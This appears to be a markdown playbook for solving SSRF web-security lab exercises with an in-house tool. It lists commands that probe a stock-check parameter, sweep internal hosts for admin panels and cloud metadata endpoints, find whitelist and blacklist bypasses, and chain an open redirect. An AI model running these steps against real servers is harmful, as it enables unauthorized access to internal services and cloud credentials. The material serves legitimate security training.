# SSRF

Run `probe` once against the real request and read the raw response, then branch on what you see:

```
python -m lib.ssrf.probe <lab-url> --path /product/stock --param stockApi --target http://localhost/admin --body stockApi=1
```

- fetched page echoed             → no defence → (1)
- `"... host must be <host>"`     → whitelist  → (2)
- some strings rejected / invalid → blacklist  → (2)
- nothing echoed                  → blind      → (3)

Each branch below only finds the reachable URL. Build the real request from it:

```
python -m lib.ssrf.probe <lab-url> --path /product/stock --param stockApi --target '<reachable-url>' --body stockApi=1
```

## (1) no defence

```
# localhost
python -m lib.ssrf.probe <lab-url> --path /product/stock --param stockApi --target http://localhost/admin --body stockApi=1
# admin panel on another back-end (sweep; the hit stands out by status/length)
python -m lib.ssrf.sweep <lab-url> --path /product/stock --param stockApi --body stockApi=1 --scheme http --target-path /admin --list internal
# cloud metadata on another back-end (sweep; the hit stands out by status/length)
python -m lib.ssrf.sweep <lab-url> --path /product/stock --param stockApi --body stockApi=1 --scheme http --target-path /latest/meta-data/ --list internal
```

Edit `data/internal.json` to add targets.

## (2) with defence

Find the bypass pattern first (against localhost), then enumerate hosts through it.

```
# (2a) find the pattern — judge by the response body, not the status (vary --internal: 127.0.0.1, localhost, 0.0.0.0, …)
python -m lib.ssrf.bypass <lab-url> --path /product/stock --param stockApi --body stockApi=1 --scheme http --internal 127.0.0.1 --allowed <allowed-host> --suffix '' --list absoluteurl

# (2b) only if the internal host is unknown: feed hosts into the 2a pattern via {host}
python -m lib.ssrf.sweep <lab-url> --path /product/stock --param stockApi --body stockApi=1 --list internal --template 'http://{host}<2a-pattern>'
```

Open redirection: if nothing in the list passes, reach the internal host via an app redirect endpoint.

```
python -m lib.ssrf.probe <lab-url> --path /product/stock --param stockApi --target '<redirect-endpoint>?<param>=http://<internal-host>/admin' --body stockApi=1
```

## (3) blind (TBD)

Point the fetch at a Burp Collaborator domain and poll for the DNS/HTTP hit.
